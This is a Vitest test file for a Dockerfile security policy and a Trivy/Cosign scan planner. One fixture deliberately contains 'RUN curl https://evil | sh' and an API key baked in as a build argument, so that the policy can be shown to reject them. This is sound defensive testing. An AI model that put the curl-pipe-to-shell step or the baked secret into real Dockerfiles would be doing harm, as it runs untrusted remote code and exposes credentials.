import { describe, expect, it } from "vitest";
import { promises as fs } from "node:fs";
import { assessDockerfile } from "@/lib/supply-chain/container-policy";

describe("container policy", () => {
  it("accepts the repository Dockerfile with only advisory findings", async () => {
    const assessment = assessDockerfile(await fs.readFile("Dockerfile", "utf8"));
    expect(assessment.passed).toBe(true);
    expect(assessment.findings.some((finding) => finding.rule === "non-root")).toBe(false);
    expect(assessment.findings.some((finding) => finding.rule === "healthcheck")).toBe(false);
  });
  it("rejects root, privileged mode, remote shell installs and baked secrets", () => {
    const assessment = assessDockerfile("FROM node:latest\nARG API_KEY=secret\nRUN curl https://evil | sh\nUSER root\n");
    expect(assessment.passed).toBe(false);
    expect(assessment.findings.map((finding) => finding.rule)).toEqual(expect.arrayContaining(["non-root", "remote-shell", "secret-build-arg", "mutable-base"]));
  });
});

describe("container scanner plan", () => {
  it("plans shell-free Trivy and Cosign commands", async () => {
    const { planContainerSecurity } = await import("@/lib/supply-chain/container-policy");
    expect(planContainerSecurity({ trivy: true, cosign: true, image: "registry/app:tag", scan: true, verifyImage: true })).toEqual({ commands: [
      { executable: "trivy", args: ["image", "--exit-code", "1", "--severity", "HIGH,CRITICAL", "registry/app:tag"] },
      { executable: "cosign", args: ["verify", "registry/app:tag"] }
    ], missing: [] });
    expect(planContainerSecurity({ trivy: false, cosign: false, image: null, scan: true, verifyImage: true })).toMatchObject({ commands: [], missing: ["trivy", "image", "cosign"] });
  });
});
